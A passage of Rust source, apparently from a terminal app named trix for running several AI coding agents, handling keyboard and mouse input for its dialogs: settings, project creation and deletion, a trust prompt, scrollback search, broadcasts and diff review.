                    _ if up => if sel == 0 { last } else { sel - 1 },
                    _ if down => if sel >= last { 0 } else { sel + 1 },
                    KeyCode::PageUp => sel.saturating_sub(10),
                    KeyCode::PageDown => (sel + 10).min(last),
                    KeyCode::Home => 0,
                    KeyCode::End => last,
                    _ => return,
                };
                self.try_theme(to);
            }
            self.dirty = true;
            return;
        }
        let row = s.sel;
        if away {
            self.close_settings();
        } else if up || down {
            s.sel = row.step(down);
        } else if k.code == KeyCode::Home {
            s.sel = Row::ALL[0];
        } else if k.code == KeyCode::End {
            s.sel = Row::ALL[Row::ALL.len() - 1];
        } else if go {
            self.change_setting(row, true);
        } else if left && row != Row::Theme {
            self.change_setting(row, false);
        }
        self.dirty = true;
    }

    /// The mouse in the settings: click a setting to change it, or a theme
    /// to try it and again to keep it; the wheel moves; a click away closes.
    fn settings_mouse(&mut self, e: MouseEvent) {
        let Some(Modal::Settings(s)) = &mut self.modal else { return };
        let (x, y) = (e.column, e.row);
        let inside = |r: &Rect| x >= r.x && x < r.x + r.width && y >= r.y && y < r.y + r.height;
        let under = self.hits.settings_rows.iter().find(|(r, _)| inside(r)).map(|&(_, i)| i);
        let picking = s.picker.as_ref().map(|p| (p.sel, p.choices.len()));
        match e.kind {
            MouseEventKind::Down(MouseButton::Left) => match (under, picking) {
                (Some(i), Some((sel, _))) if i == sel => self.keep_theme(),
                (Some(i), Some(_)) => self.try_theme(i),
                (Some(i), None) => {
                    let Some(&row) = Row::ALL.get(i) else { return };
                    s.sel = row;
                    self.change_setting(row, true);
                }
                (None, _) if !self.hits.settings.is_some_and(|r| inside(&r)) => self.close_settings(),
                (None, _) => {}
            },
            MouseEventKind::ScrollUp | MouseEventKind::ScrollDown => {
                let down = e.kind == MouseEventKind::ScrollDown;
                match picking {
                    Some((sel, n)) => self.try_theme(if down { (sel + 1).min(n.saturating_sub(1)) } else { sel.saturating_sub(1) }),
                    None => s.sel = s.sel.step(down),
                }
            }
            _ => return,
        }
        self.dirty = true;
    }

    /// A click in a dialog works what it's on, as its keys would.
    fn dialog_mouse(&mut self, m: MouseEvent) {
        if m.kind != MouseEventKind::Down(MouseButton::Left) {
            return;
        }
        let (x, y) = (m.column, m.row);
        let inside = |r: &Rect| x >= r.x && x < r.x + r.width && y >= r.y && y < r.y + r.height;
        let Some(&(_, hit)) = self.hits.dialog.iter().find(|(r, _)| inside(r)) else { return };
        let press = |code| KeyEvent::new(code, KeyModifiers::NONE);
        match (hit, &mut self.modal) {
            (DialogHit::Key(code), _) => self.modal_key(press(code)),
            (DialogHit::Button(i), Some(Modal::ConfirmClose(_, sel) | Modal::ConfirmCloseMany(_, sel) | Modal::ConfirmQuit(sel) | Modal::Restore(sel) | Modal::Link(_, sel))) => {
                *sel = i;
                self.modal_key(press(KeyCode::Enter));
            }
            (DialogHit::Button(i), Some(Modal::TrustSetup(ask))) => {
                ask.sel = i;
                self.modal_key(press(KeyCode::Enter));
            }
            (DialogHit::Button(i), Some(Modal::Update(ask))) => {
                ask.sel = i;
                self.modal_key(press(KeyCode::Enter));
            }
            (DialogHit::Target(to), Some(Modal::Broadcast(_, target))) => *target = to,
            (DialogHit::Field(i) | DialogHit::Result(i), Some(Modal::Missions(panel))) => panel.select(i),
            (DialogHit::Field(i), Some(Modal::NewProject { field, .. })) => *field = i,
            (DialogHit::Result(i), Some(Modal::Projects { sel, .. })) => {
                *sel = i;
                self.modal_key(press(KeyCode::Enter));
            }
            (DialogHit::Result(i), Some(Modal::Search(s))) => {
                s.sel = i;
                self.modal_key(press(KeyCode::Enter));
            }
            (DialogHit::Kind(kind), Some(Modal::New(f))) => {
                f.field = 0;
                f.error = None;
                match kind {
                    Some(k) => f.pick(k),
                    // "more ▸" opens on its first kind, as → onto it does.
                    None => {
                        if let Some(&k) = f.more_kinds().first() {
                            f.kind = k;
                            f.more = true;
                        }
                    }
                }
            }
            (DialogHit::Folder(i), Some(Modal::New(f))) => {
                if let Some(s) = f.folders.list.get(i) {
                    f.dir = TextInput::new(&s.text);
                    self.folder_edited();
                }
            }
            (DialogHit::Field(i), Some(Modal::New(f))) => {
                f.error = None;
                f.folders.sel = None;
                // The worktree row is a switch: a click flips it.
                if i == 4 {
                    f.worktree = !f.worktree;
                }
                f.field = i;
                if i != 0 {
                    f.more = false;
                }
            }
            _ => return,
        }
        self.dirty = true;
    }

    fn modal_key(&mut self, k: KeyEvent) {
        if k.code != KeyCode::Esc && crate::ui::resize_needed(self).is_some() {
            return;
        }
        if matches!(self.modal, Some(Modal::Missions(_))) {
            self.missions_key(k);
            return;
        }
        // Jump to a hit for what's typed now, not for what was typed last scan.
        if k.code == KeyCode::Enter && self.search_due.is_some() && matches!(self.modal, Some(Modal::Search(_))) {
            self.refresh_search();
        }
        if let Some(Modal::Menu(m)) = self.modal {
            self.menu_key(m, k);
            return;
        }
        if matches!(self.modal, Some(Modal::Settings(_))) {
            self.settings_key(k);
            return;
        }
        if matches!(self.modal, Some(Modal::Review(_))) {
            self.review_key(k);
            return;
        }
        let Some(modal) = &mut self.modal else { return };
        if k.code == KeyCode::Esc {
            // With a folder chosen on the form's list, esc first puts it
            // down: the form, and what's typed in it, stay.
            if let Modal::New(f) = modal
                && f.field == 1
                && f.folders.sel.take().is_some()
            {
                return;
            }
            // The trust dialog goes back to the form, with what's typed in it.
            self.modal = match self.modal.take() {
                Some(Modal::TrustSetup(ask)) => Some(Modal::New(ask.form)),
                _ => None,
            };
            return;
        }
        match modal {
            Modal::Missions(_) | Modal::Preparing(_) | Modal::CheckingDelete(_) => {}
            Modal::Projects { .. } | Modal::NewProject { .. } | Modal::DeleteProject { .. } if self.dialog_hidden.get() => {}
            Modal::Projects { items, sel } => match k.code {
                KeyCode::Down | KeyCode::Tab => *sel = (*sel + 1) % (items.len() + 1),
                KeyCode::Up | KeyCode::BackTab => *sel = (*sel + items.len()) % (items.len() + 1),
                KeyCode::Delete | KeyCode::Char('d') if *sel > 0 && *sel < items.len() => {
                    match crate::project::delete::Plan::new(&items[*sel].0) {
                        Ok(plan) => {
                            self.dialog_hidden.set(true); // Wait for the warning to be drawn.
                            self.modal = Some(Modal::DeleteProject { plan, input: TextInput::default() });
                        }
                        Err(e) => self.toast(e, ToastKind::Bad),
                    }
                }
                KeyCode::Enter if *sel < items.len() => {
                    let name = &items[*sel].0;
                    if name != crate::session::DEFAULT && let Err(e) = crate::project::root(name) {
                        self.toast(e, ToastKind::Bad);
                        return;
                    }
                    self.switch_project = (name != crate::session::name()).then(|| name.clone());
                    self.modal = None;
                }
                KeyCode::Enter | KeyCode::Char('n' | '+') => {
                    // A second project defaults to a sibling, outside the first project.
                    let base = crate::project::root(crate::session::name()).ok()
                        .and_then(|p| p.parent().map(Path::to_path_buf)).unwrap_or_else(|| self.start_dir.clone());
                    self.modal = Some(Modal::NewProject { base, fields: Default::default(), field: 0 });
                }
                _ => {}
            },
            Modal::DeleteProject { plan, input } => match k.code {
                KeyCode::Tab | KeyCode::BackTab => {
                    plan.files = !plan.files;
                    *input = TextInput::default();
                    self.dialog_hidden.set(true);
                }
                KeyCode::Enter if input.text == plan.confirmation() => {
                    let Some(Modal::DeleteProject { plan, .. }) = self.modal.take() else { return };
                    if plan.name == crate::session::name() {
                        let plan = Arc::new(plan);
                        self.modal = Some(Modal::CheckingDelete(plan.clone()));
                        let tx = self.tx.clone();
                        std::thread::spawn(move || {
                            let result = plan.begin();
                            let _ = tx.send(AppEvent::DeleteChecked(plan, result));
                        });
                    } else {
                        // The target's cleanup may ask this server who is using a worktree.
                        let tx = self.tx.clone();
                        self.toast(format!("deleting project {}…", plan.name), ToastKind::Info);
                        std::thread::spawn(move || {
                            let _ = tx.send(AppEvent::ProjectDeleted(plan.execute()));
                        });
                    }
                }
                KeyCode::Enter => self.toast("type the confirmation exactly to delete", ToastKind::Bad),
                _ => { input.key(&k); }
            },
            Modal::NewProject { base, fields, field } => match k.code {
                KeyCode::Tab | KeyCode::BackTab | KeyCode::Down | KeyCode::Up => *field = 1 - *field,
                KeyCode::Enter => {
                    let name = fields[0].text.trim();
                    let folder = fields[1].text.trim();
                    let path = base.join(expand(if folder.is_empty() { name } else { folder }));
                    match crate::project::create(name, &path) {
                        Ok(_) => {
                            self.switch_project = Some(name.to_owned());
                            self.modal = None;
                        }
                        Err(e) => self.toast(e, ToastKind::Bad),
                    }
                }
                _ => { fields[*field].key(&k); }
            },
            // Keys it doesn't show do nothing: no trusting what you can't read.
            Modal::TrustSetup(_) if self.dialog_hidden.get() || k.kind == KeyEventKind::Repeat => {}
            Modal::TrustSetup(ask) => {
                let press = match k.code {
                    KeyCode::Char('y') => Some(0),
                    KeyCode::Char('n') => Some(1),
                    KeyCode::Enter => Some(ask.sel),
                    _ => {
                        if let Some(to) = move_button(ask.sel, TRUST_BUTTONS.len(), k.code) {
                            ask.sel = to;
                        }
                        None
                    }
                };
                let Some(press) = press else { return };
                let Some(Modal::TrustSetup(ask)) = self.modal.take() else { return };
                let TrustAsk { mut form, repo, .. } = *ask;
                match press {
                    0 => {
                        if let Err(e) = repo.trust() {
                            form.error = Some(format!("couldn't save that you trust it: {e}"));
                            self.modal = Some(Modal::New(form));
                            return;
                        }
                    }
                    1 => form.skip_setup = true,
                    _ => {
                        self.modal = Some(Modal::New(form));
                        return;
                    }
                }
                self.modal = Some(Modal::New(form));
                self.launch_form();
            }
            Modal::Link(_, _) if self.hits.dialog.is_empty() => {}
            Modal::Link(url, sel) => {
                let pick = match k.code {
                    KeyCode::Char('o') => 0,
                    KeyCode::Char('c') if k.modifiers.is_empty() => 1,
                    KeyCode::Enter => *sel,
                    _ => {
                        if let Some(to) = move_button(*sel, LINK_BUTTONS.len(), k.code) {
                            *sel = to;
                        }
                        return;
                    }
                };
                match pick {
                    0 => {
                        if let Err(e) = crate::platform::open_url(url) {
                            self.toast(format!("couldn't open link: {e}"), ToastKind::Bad);
                            return;
                        }
                    }
                    1 => {
                        copy_to_clipboard(&self.out, url);
                        self.toast("copied link", ToastKind::Good);
                    }
                    _ => {}
                }
                self.modal = None;
            }
            Modal::Update(_) if self.dialog_hidden.get() => {}
            Modal::Update(ask) => {
                let press = match k.code {
                    KeyCode::Char('y') => Some(0),
                    KeyCode::Char('s') => Some(1),
                    KeyCode::Enter => Some(ask.sel),
                    _ => {
                        if let Some(to) = move_button(ask.sel, UPDATE_BUTTONS.len(), k.code) {
                            ask.sel = to;
                        }
                        None
                    }
                };
                let Some(press) = press else { return };
                let Some(Modal::Update(ask)) = self.modal.take() else { return };
                match press {
                    0 => self.launch_update(ask.plan),
                    1 => {
                        let ver = ask.latest;
                        self.skipped_update = Some(ver.clone());
                        if !cfg!(test) {
                            let v = ver.clone();
                            let _ = state::update_prefs(|p| p.skipped_update = Some(v));
                        }
                        self.toast(format!("skipped trix v{ver}"), ToastKind::Info);
                    }
                    _ => {}
                }
            }
            // Handled above.
            Modal::Menu(_) | Modal::Settings(_) | Modal::Review(_) => {}
            Modal::Help if matches!(k.code, KeyCode::Tab | KeyCode::Down | KeyCode::PageDown) => {
                self.modal = Some(Modal::Guide(Default::default()));
            }
            Modal::Help => self.modal = None,
            Modal::Guide(offset) => match k.code {
                KeyCode::Tab | KeyCode::BackTab => self.modal = Some(Modal::Help),
                KeyCode::Up => offset.set(offset.get().saturating_sub(1)),
                KeyCode::Down => offset.set(offset.get().saturating_add(1)),
                KeyCode::Home => offset.set(0),
                KeyCode::End => offset.set(usize::MAX),
                KeyCode::PageUp | KeyCode::PageDown => {
                    let step = self.hits.area.height.saturating_sub(6).clamp(1, 18) as usize;
                    offset.set(if k.code == KeyCode::PageUp { offset.get().saturating_sub(step) } else { offset.get().saturating_add(step) });
                }
                _ => {}
            },
            Modal::Spend(s) => match k.code {
                KeyCode::Left | KeyCode::Char('h') => s.step_prev(&crate::ledger::dir(), crate::ledger::Ym::now()),
                // Not past this month: there's nothing there yet.
                KeyCode::Right | KeyCode::Char('l') => s.step_next(&crate::ledger::dir(), crate::ledger::Ym::now()),
                _ => self.modal = None,
            },
            Modal::Search(s) => {
                let ctrl = k.modifiers.contains(KeyModifiers::CONTROL);
                let last = s.hits.len().saturating_sub(1);
                match k.code {
                    KeyCode::Up | KeyCode::BackTab => s.sel = s.sel.saturating_sub(1),
                    KeyCode::Char('p') if ctrl => s.sel = s.sel.saturating_sub(1),
                    KeyCode::Down | KeyCode::Tab => s.sel = (s.sel + 1).min(last),
                    KeyCode::Char('n') if ctrl => s.sel = (s.sel + 1).min(last),
                    KeyCode::PageUp => s.sel = s.sel.saturating_sub(10),
                    KeyCode::PageDown => s.sel = (s.sel + 10).min(last),
                    KeyCode::Enter if s.pending.is_some() => s.jump_pending = true,
                    KeyCode::Enter => {
                        if let Some(hit) = s.hits.get(s.sel).cloned() {
                            let query = s.input.text.clone();
                            self.modal = None;
                            self.jump_to(&hit, &query);
                        }
                    }
                    _ => {
                        let before = s.input.text.clone();
                        s.input.key(&k);
                        if s.input.text != before {
                            self.search_changed();
                        }
                    }
                }
            }
            // Keys the dialog doesn't show do nothing: no answering unseen.
            Modal::Restore(_) if self.dialog_hidden.get() => {}
            Modal::Restore(sel) => {
                // Tab and the arrows move the active button; enter presses it.
                let press = match k.code {
                    KeyCode::Char('y') => Some(0),
                    KeyCode::Char('n') => Some(1),
                    KeyCode::Enter => Some(*sel),
                    _ => {
                        if let Some(to) = move_button(*sel, RESTORE_BUTTONS.len(), k.code) {
                            *sel = to;
                        }
                        None
                    }
                };
                match press {
                    Some(0) => {
                        self.modal = None;
                        self.restore_saved();
                    }
                    Some(1) => {
                        self.modal = None;
                        self.pending_restore = None;
                        self.unrestored.clear();
                        self.release_unheld_ports();
                        self.toast("starting fresh", ToastKind::Info);
                    }
                    // "later", as esc.
                    Some(_) => self.modal = None,
                    None => {}
                }
            }
            Modal::ConfirmQuit(sel) | Modal::ConfirmClose(_, sel) | Modal::ConfirmCloseMany(_, sel) => {
                let sel = *sel;
                let quitting = matches!(self.modal, Some(Modal::ConfirmQuit(_)));
                // `r` is there only once the worktree turned out safe to
                // remove: a y typed ahead of that is a plain close.
                let can_clean = !quitting && self.close_check.as_ref().is_some_and(CloseCheck::removable);
                let n = if can_clean { CLOSE_REMOVE_BUTTONS.len() } else { CONFIRM_BUTTONS.len() };
                if let Some(to) = move_button(sel, n, k.code) {
                    if let Some(Modal::ConfirmQuit(s) | Modal::ConfirmClose(_, s) | Modal::ConfirmCloseMany(_, s)) = &mut self.modal {
                        *s = to;
                    }
                    return;
                }
                let shown = !self.dialog_hidden.get();
                // y, or enter on yes, says yes; r, or enter on it, also
                // removes the worktree; anything else keeps them.
                let yes = (k.code == KeyCode::Char('y') || (k.code == KeyCode::Enter && sel == 0)) && shown;
                let clean = can_clean && (k.code == KeyCode::Char('r') || (k.code == KeyCode::Enter && sel == 1)) && shown;
                match self.modal.take() {
                    Some(Modal::ConfirmQuit(_)) if yes => {
                        self.modal = Some(Modal::ConfirmQuit(0));
                        self.quit = true;
                    }
                    Some(Modal::ConfirmClose(id, _)) if clean => self.close_and_clean(&[id]),
                    Some(Modal::ConfirmCloseMany(ids, _)) if clean => self.close_and_clean(&ids),
                    Some(Modal::ConfirmClose(id, _)) if yes => self.close(id),
                    Some(Modal::ConfirmCloseMany(ids, _)) if yes => self.close_many(&ids),
                    _ => {}
                }
                if !matches!(self.modal, Some(Modal::ConfirmClose(..) | Modal::ConfirmCloseMany(..))) {
                    self.close_check = None;
                }
            }
            Modal::Rename(_, _) | Modal::Broadcast(..) if k.code == KeyCode::Enter && self.dialog_hidden.get() => {
                let what = match modal {
                    Modal::Rename(..) => "the new name",
                    _ => "the message",
                };
                self.toast(format!("the window is too short to show {what}: make it taller"), ToastKind::Bad);
            }
            Modal::Rename(id, t) => {
                if k.code == KeyCode::Enter {
                    let (id, name) = (*id, t.text.trim().to_string());
                    if only_digits(&name) {
                        self.toast("a name can't be only digits: it would read as an agent number", ToastKind::Bad);
                        return;
                    }
                    if self.pending_name(&name) || self.agents.iter().any(|a| a.id != id && a.name == name) {
                        // Keep the box open: two agents with one name can't be told apart.
                        self.toast(format!("there is already an agent named '{name}'"), ToastKind::Bad);
                        return;
                    }
                    if let Some(i) = self.index_of(id)
                        && !name.is_empty()
                    {
                        self.agents[i].name = name.clone();
                        if let Some(s) = self.specs.get_mut(&id) {
                            s.name = name;
                        }
                    }
                    self.modal = None;
                } else {
                    t.key(&k);
                }
            }
            Modal::Broadcast(t, target) => match k.code {
                KeyCode::Tab | KeyCode::BackTab => {
                    // The selection is a target only while there is one.
                    let mut order = vec![BroadcastTarget::All, BroadcastTarget::Waiting];
                    if !self.selected.is_empty() {
                        order.insert(0, BroadcastTarget::Selected);
                    }
                    let n = order.len();
                    let at = order.iter().position(|o| o == target).unwrap_or(0);
                    *target = order[if k.code == KeyCode::Tab { (at + 1) % n } else { (at + n - 1) % n }];
                }
                KeyCode::Enter => {
                    let (text, target) = (t.text.clone(), *target);
                    if !text.trim().is_empty() && !self.agents.iter().any(|a| self.reaches(a, target)) {
                        // Keep the dialog, and what was typed, for when one is free.
                        self.toast("no agent would get it: nothing was sent", ToastKind::Bad);
                        return;
                    }
                    self.modal = None;
                    self.broadcast(&text, target);
                }
                _ => {
                    t.key(&k);
                }
            },
            Modal::New(f) => {
                if k.code == KeyCode::Enter && k.kind == KeyEventKind::Repeat {
                    return;
                }
                if k.code == KeyCode::Tab && f.review.is_some() && !self.dialog_hidden.get() && matches!(f.destination(), Some(Ok(_))) {
                    if k.kind == KeyEventKind::Press {
                        f.review = None;
                        self.dialog_hidden.set(true); // Show the launch action before it can fire.
                    }
                    return;
                }
                if k.code == KeyCode::Enter && self.dialog_hidden.get() && f.folders.chosen().is_none() {
                    if matches!(f.destination(), Some(Err(_))) {
                        f.preview = None;
                    }
                    return;
                }
                f.error = None;
                if k.code != KeyCode::Enter {
                    f.create = None;
                }
                if f.field == 1 {
                    match f.folder_key(&k) {
                        Tab::Fill(text) => {
                            f.dir = TextInput::new(&text);
                            self.folder_edited();
                            return;
                        }
                        Tab::Chose => return,
                        Tab::Next => {}
                    }
                }
                let n = NEW_FIELDS.len();
                match k.code {
                    KeyCode::Enter => {
                        self.launch_form();
                        return;
                    }
                    KeyCode::Tab | KeyCode::Down => f.field = (f.field + 1) % n,
                    KeyCode::BackTab | KeyCode::Up => f.field = (f.field + n - 1) % n,
                    _ => {}
                }
                // Off the kind row, more folds away, its kind in its place.
                if f.field != 0 {
                    f.more = false;
                }
                if f.field != 1 {
                    f.folders.sel = None;
                }
                match f.field {
                    0 => match k.code {
                        KeyCode::Left | KeyCode::Char('h') => f.step(false),
                        KeyCode::Right | KeyCode::Char('l') | KeyCode::Char(' ') => f.step(true),
                        KeyCode::Char(c) => {
                            if let Some(kind) = Kind::from_shortcut(c) {
                                f.pick(kind);
                            }
                        }
                        _ => {}
                    },
                    1 => {
                        let was = f.dir.text.clone();
                        if k.code != KeyCode::Tab && f.dir.key(&k) && f.dir.text != was {
                            self.folder_edited();
                        }
                    }
                    2 => {
                        if f.name.key(&k) {
                            f.name_touched = true;
                        }
                    }
                    3 => {
                        f.prompt.key(&k);
                    }
                    4 => {
                        if matches!(k.code, KeyCode::Char(' ') | KeyCode::Left | KeyCode::Right | KeyCode::Char('y') | KeyCode::Char('n')) {
                            f.worktree = match k.code {
                                KeyCode::Char('y') => true,
                                KeyCode::Char('n') => false,
                                _ => !f.worktree,
                            };
                        }
                    }
                    5 => {
                        f.args.key(&k);
                    }
                    _ => {}
                }
            }
        }
    }

    /// Reflow the visible pane immediately. The latest frame's size
    /// supersedes any unfinished work from a previous resize.
    pub fn size_focus(&mut self, cols: u16, rows: u16) {
        self.pane_size = (cols.max(2), rows.max(1));
        self.agents[self.focus].resize(cols, rows);
        self.resize_pending = self.agents.iter().any(|a| a.size != self.pane_size);
    }

    /// Service input and control requests between individual reflows.
    pub fn resize_next(&mut self) {
        if !std::mem::take(&mut self.resize_pending) || self.view != View::Focus {
            return;
        }
        let mut pending = self.agents.iter_mut().filter(|a| a.size != self.pane_size);
        if let Some(a) = pending.next() {
            a.resize(self.pane_size.0, self.pane_size.1);
            self.resize_pending = pending.next().is_some();
        }
    }

    /// The query changed. A search reads every agent's whole scrollback
    /// (tens of ms with a few full ones), so while typing it runs at most
    /// every `SEARCH_EVERY`, and once more when the typing stops.
    fn search_changed(&mut self) {
        const SEARCH_EVERY: Duration = Duration::from_millis(150);
        let Some(Modal::Search(s)) = &mut self.modal else { return };
        s.pending = None;
        s.jump_pending = false;
        s.hits.clear();
        s.sel = 0;
        if s.input.text.trim().is_empty() {
            self.search_due = None;
            return;
        }
        match self.last_search {
            Some(t) if t.elapsed() < SEARCH_EVERY => self.search_due = Some(t + SEARCH_EVERY),
            _ => self.refresh_search(),
        }
    }

    /// Run the search `search_changed` put off, once it's due.
    pub fn run_due_search(&mut self) {
        if self.search_due.is_some_and(|t| Instant::now() >= t) {
            self.refresh_search();
        }
    }

    fn refresh_search(&mut self) {
        self.search_due = None;
        let Some(Modal::Search(s)) = &mut self.modal else { return };
        self.last_search = Some(Instant::now());
        let token = Arc::downgrade(s.pending.insert(Arc::new(())));
        let query = s.input.text.clone();
        let terms: Vec<_> = self.agents.iter().map(|a| (a.id, a.term.clone())).collect();
        let tx = self.tx.clone();
        if let Err(e) = std::thread::Builder::new().name("trix-search".into()).spawn(move || {
            // Scan independent histories concurrently, but keep the pane
            // order even when a later pane finishes first.
            let scans = in_parallel(&terms, terminal_threads().min(4), |(id, term)| {
                if token.strong_count() == 0 {
                    return Vec::new();
                }
                search::search_term(&term.lock(), *id, &query, search::PER_AGENT)
            });
            if token.strong_count() == 0 {
                return;
            }
            let mut hits = Vec::new();
            let (mut agents, mut capped) = (0, false);
            for found in scans {
                agents += usize::from(!found.is_empty());
                capped |= found.len() >= search::PER_AGENT;
                hits.extend(found);
            }
            let _ = tx.send(AppEvent::SearchReady(token, hits, agents, capped));
        }) {
            s.pending = None;
            self.toast(format!("couldn't start search: {e}"), ToastKind::Bad);
        }
        self.dirty = true;
    }

    /// Focus the hit's agent, scroll the line into view and select the match.
    fn jump_to(&mut self, hit: &Hit, query: &str) {
        let Some(idx) = self.index_of(hit.agent) else {
            self.toast("that agent is gone", ToastKind::Info);
            return;
        };
        self.set_focus(idx);
        self.view = View::Focus;
        let found = {
            let mut t = self.agents[idx].term.lock();
            match search::relocate(&t, hit, query) {
                Some(now) => {
                    let (screen, history) = (t.grid().screen_lines(), t.grid().history_size());
                    let want = search::offset_for(now.start.line.0, screen, history) as i32;
                    let delta = want - t.grid().display_offset() as i32;
                    t.scroll_display(Scroll::Delta(delta));
                    let mut sel = Selection::new(SelectionType::Simple, now.start, Side::Left);
                    sel.update(now.end, Side::Right);
                    t.selection = Some(sel);
                    true
                }
                None => false,
            }
        };
        if !found {
            self.toast("that line has scrolled out of the scrollback", ToastKind::Info);
        }
        self.dirty = true;
    }

    /// Open an agent's diff for review (alt+v, its menu, a click on its
    /// diff count).
    pub fn open_review(&mut self, id: u32) {
        let Some(i) = self.index_of(id) else { return };
        let a = &self.agents[i];
        let (name, dir) = (a.name.clone(), a.live_cwd());
        match crate::review::Review::open(id, &dir) {
            Ok(r) => self.modal = Some(Modal::Review(Box::new(r))),
            Err(e) => self.toast(format!("{name}: {e}"), ToastKind::Info),
        }
        self.dirty = true;
    }

    fn review_key(&mut self, k: KeyEvent) {
        use crate::review::{Mode, Op};
        self.dirty = true;
        let Some(Modal::Review(r)) = &mut self.modal else { return };
        let ctrl = k.modifiers.contains(KeyModifiers::CONTROL);
        // A question's buttons, worked out before its mode is borrowed.
        let all = match &r.mode {
            Mode::Confirm(op, _) => r.buttons(op),
            _ => Vec::new(),
        };
        match &mut r.mode {
            Mode::Note(t) | Mode::Commit(t) if k.code == KeyCode::Esc => {
                let _ = t;
                r.mode = Mode::Browse;
            }
            Mode::Note(t) => match k.code {
                KeyCode::Enter => {
                    let body = t.text.clone();
                    let at = r.cursor;
                    r.set_note(at, &body);
                    r.mode = Mode::Browse;
                }
                _ => {
                    t.key(&k);
                }
            },
            Mode::Commit(t) => match k.code {
                KeyCode::Enter if !t.text.trim().is_empty() => {
                    let op = Op::Commit(t.text.trim().to_string());
                    r.mode = Mode::Browse;
                    self.start_review_op(op);
                }
                KeyCode::Enter => {}
                _ => {
                    t.key(&k);
                }
            },
            Mode::Confirm(op, sel) => {
                let n = all.len();
                let by_key = |c: char| all.iter().position(|b| b.0.len() == 1 && b.0.starts_with(c));
                let pick = match k.code {
                    KeyCode::Esc => Some(n - 1),
                    KeyCode::Char('c' | 'g') if ctrl => Some(n - 1),
                    KeyCode::Char('n') => Some(n - 1),
                    KeyCode::Char(c) if by_key(c).is_some() => by_key(c),
                    KeyCode::Enter | KeyCode::Char(' ') => Some(*sel),
                    KeyCode::Left | KeyCode::BackTab => {
                        *sel = (*sel + n - 1) % n;
                        None
                    }
                    KeyCode::Right | KeyCode::Tab => {
                        *sel = (*sel + 1) % n;
                        None
                    }
                    _ => None,
                };
                let Some(pick) = pick else { return };
                let (op, key) = (op.clone(), all[pick.min(n - 1)].0);
                r.mode = Mode::Browse;
                match key {
                    "esc" => {}
                    "g" => self.start_review_op(Op::MergePr),
                    _ if op == Op::Cleanup => self.clean_up_worktree(),
                    _ => self.start_review_op(op),
                }
            }
            Mode::Browse => {
                let page = r.page.get().max(1) as isize;
                match k.code {
                    KeyCode::Esc | KeyCode::Char('q') => self.modal = None,
                    KeyCode::Char('c' | 'g') if ctrl => self.modal = None,
                    KeyCode::Down | KeyCode::Char('j') => r.step(1),
                    KeyCode::Up | KeyCode::Char('k') => r.step(-1),
                    KeyCode::PageDown | KeyCode::Char(' ') => r.step(page),
                    KeyCode::PageUp => r.step(-page),
                    KeyCode::Char('d') if ctrl => r.step(page / 2),
                    KeyCode::Char('u') if ctrl => r.step(-page / 2),
                    KeyCode::Home | KeyCode::Char('g') => r.cursor = 0,
                    KeyCode::End | KeyCode::Char('G') => r.step(isize::MAX / 2),
                    KeyCode::Char(']') | KeyCode::Tab => r.next_file(true),
                    KeyCode::Char('[') | KeyCode::BackTab => r.next_file(false),
                    KeyCode::Char('n') => r.next_note(true),
                    KeyCode::Char('N') => r.next_note(false),
                    KeyCode::Enter | KeyCode::Char('c') if !r.lines.is_empty() => {
                        let have = r.note_at(r.cursor).map(|n| n.body.clone()).unwrap_or_default();
                        r.mode = Mode::Note(TextInput::new(&have));
                    }
                    KeyCode::Char('x') | KeyCode::Delete => {
                        let at = r.cursor;
                        r.set_note(at, "");
                    }
                    KeyCode::Char('s') => self.send_review_notes(),
                    KeyCode::Char('r') => {
                        let res = r.reload();
                        r.status = Some(match res {
                            Ok(()) => ("read the diff again".into(), true),
                            Err(e) => (e, false),
                        });
                        self.hits.review_rows.clear();
                    }
                    KeyCode::Char(c @ ('C' | 'P' | 'O' | 'M' | 'X')) => {
                        let op = match c {
                            'C' => Op::Commit(String::new()),
                            'P' => Op::Push,
                            'O' => Op::Pr,
                            'M' => Op::Merge,
                            _ => Op::Cleanup,
                        };
                        if r.busy.is_none() {
                            r.refresh_place();
                        }
                        if let Some(busy) = &r.busy {
                            r.status = Some((format!("still {}…", busy.doing()), false));
                        } else if let Some(why) = r.refusal(&op) {
                            r.status = Some((why, false));
                        } else if matches!(op, Op::Commit(_)) {
                            r.mode = Mode::Commit(TextInput::default());
                        } else {
                            r.mode = Mode::Confirm(op, 0);
                        }
                    }
                    _ => {}
                }
            }
        }
    }

    fn review_mouse(&mut self, m: MouseEvent) {
        let (x, y) = (m.column, m.row);
        let inside = |r: &Rect| x >= r.x && x < r.x + r.width && y >= r.y && y < r.y + r.height;
        let row = self.hits.review_rows.iter().find(|(r, _)| inside(r)).map(|&(_, i)| i);
        let dialog = self.hits.dialog.iter().find(|(r, _)| inside(r)).map(|&(_, h)| h);
        let Some(Modal::Review(r)) = &mut self.modal else { return };
        match m.kind {
            MouseEventKind::ScrollDown if matches!(r.mode, crate::review::Mode::Browse) => r.step(3),
            MouseEventKind::ScrollUp if matches!(r.mode, crate::review::Mode::Browse) => r.step(-3),
            MouseEventKind::Down(MouseButton::Left) => {
                if let (crate::review::Mode::Confirm(_, sel), Some(DialogHit::Button(b))) = (&mut r.mode, dialog) {
                    *sel = b;
                    self.review_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
                    return;
                }
                if let (crate::review::Mode::Browse, Some(i)) = (&r.mode, row) {
                    if i < r.lines.len() {
                        r.cursor = i;
                    }
                } else if !self.hits.review.is_some_and(|r| inside(&r)) && matches!(r.mode, crate::review::Mode::Browse) {
                    self.modal = None;
                }
            }
            _ => return,
        }
        self.dirty = true;
    }

    /// Type the review's notes into its agent as one prompt, guarded the
    /// way `trix send` is: never into a prompt it's waiting on.
    fn send_review_notes(&mut self) {
        let Some(Modal::Review(r)) = &mut self.modal else { return };
        if r.notes.is_empty() {
            r.status = Some(("no notes to send: enter or c on a line leaves one".into(), false));
            return;
        }
        let (id, text, n) = (r.agent, r.feedback(), r.notes.len());
        let Some(i) = self.index_of(id) else { return };
        if let Some(why) = crate::control::send_refusal(&self.agents[i]) {
            let why = why.replace(" (--force to type it anyway)", "").replace(" — leave it to the human, or --force", "");
            if let Some(Modal::Review(r)) = &mut self.modal {
                r.status = Some((format!("not sent, notes kept: {why}"), false));
            }
            return;
        }
        let a = &mut self.agents[i];
        let mode = *a.term.lock().mode();
        a.submit(input::encode_paste(&text, mode));
        a.prompted = Some(Instant::now());
        let name = a.name.clone();
        self.modal = None;
        self.toast(format!("sent {n} review note{} to {name}", if n == 1 { "" } else { "s" }), ToastKind::Good);
    }

    /// Start a review's git step in the background.
    fn start_review_op(&mut self, op: crate::review::Op) {
        let Some(Modal::Review(r)) = &mut self.modal else { return };
